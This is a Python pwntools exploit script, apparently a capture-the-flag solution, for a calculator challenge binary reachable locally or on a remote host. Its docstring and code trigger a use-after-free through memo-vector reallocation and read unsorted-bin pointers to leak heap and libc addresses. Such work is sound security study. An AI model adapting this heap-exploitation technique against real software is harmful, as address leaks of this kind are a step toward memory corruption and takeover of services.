#!/usr/bin/env python3
"""
Target unsorted bin leak (0x800 chunk from cap=128)

Strategy:
- Fill to size=127, cap=128 (one slot free for main's getMemo)
- "99" at index 0
- Input "1+2+3+99":
  - main: getMemo("1+2+3+99") -> adds at 127, size=128, cap=128 (no realloc)
  - evalAtom("1+2+3+99"):
    - getMemo("99") -> 0, ref = &memo_vec[0]
    - getMemo("1+2+3") -> adds at 128, triggers realloc cap 128->256
      - Frees 128*16 = 0x800 chunk -> UNSORTED BIN!
    - ref now points to freed unsorted bin chunk with libc pointers!
"""
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

def conn():
    if args.REMOTE:
        return remote('34.162.229.67', 5000)
    else:
        return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    p = conn()

    log.info("=== Phase 1: Quick heap leak ===")
    r = send_expr(p, "3")
    r = send_expr(p, "1+2+3")
    if r != 6:
        leaked = to_unsigned_128(r - 3)
        low = leaked & ((1 << 64) - 1)
        log.success(f"Heap leak: {hex(low << 12)}")

    log.info("\n=== Phase 2: Unsorted bin leak (cap=128) ===")
    send_expr(p, "reset")

    # Fill to size=127, cap=128
    send_expr(p, "99")  # index 0
    log.info("Filling to 127 entries...")
    for i in range(1, 127):
        send_expr(p, str(1000 + i))

    log.info("size=127, cap=128")

    # Use compound expression to trigger multiple getMemos
    r = send_expr(p, "1+2+3+99")
    log.info(f"'1+2+3+99' -> {r}")
    expected = 1 + 2 + 3 + 99  # = 105
    if r != expected:
        log.success(f"UAF! Expected {expected}, got {r}")
        # Result = (1+2+3) + garbage = 6 + garbage
        # So garbage = r - 6
        leaked = to_unsigned_128(r - 6)
        low_64 = leaked & ((1 << 64) - 1)
        high_64 = (leaked >> 64) & ((1 << 64) - 1)
        log.info(f"Low 64 (fd): {hex(low_64)}")
        log.info(f"High 64 (bk): {hex(high_64)}")
        if low_64 > 0x7f0000000000:
            log.success("Got libc pointer in fd!")
            # Unsorted bin fd points to main_arena.bins[0]
            # Offset from libc base varies by version
        if high_64 > 0x7f0000000000:
            log.success("Got libc pointer in bk!")
    else:
        log.warning("No UAF observed")

    p.close()

if __name__ == '__main__':
    main()
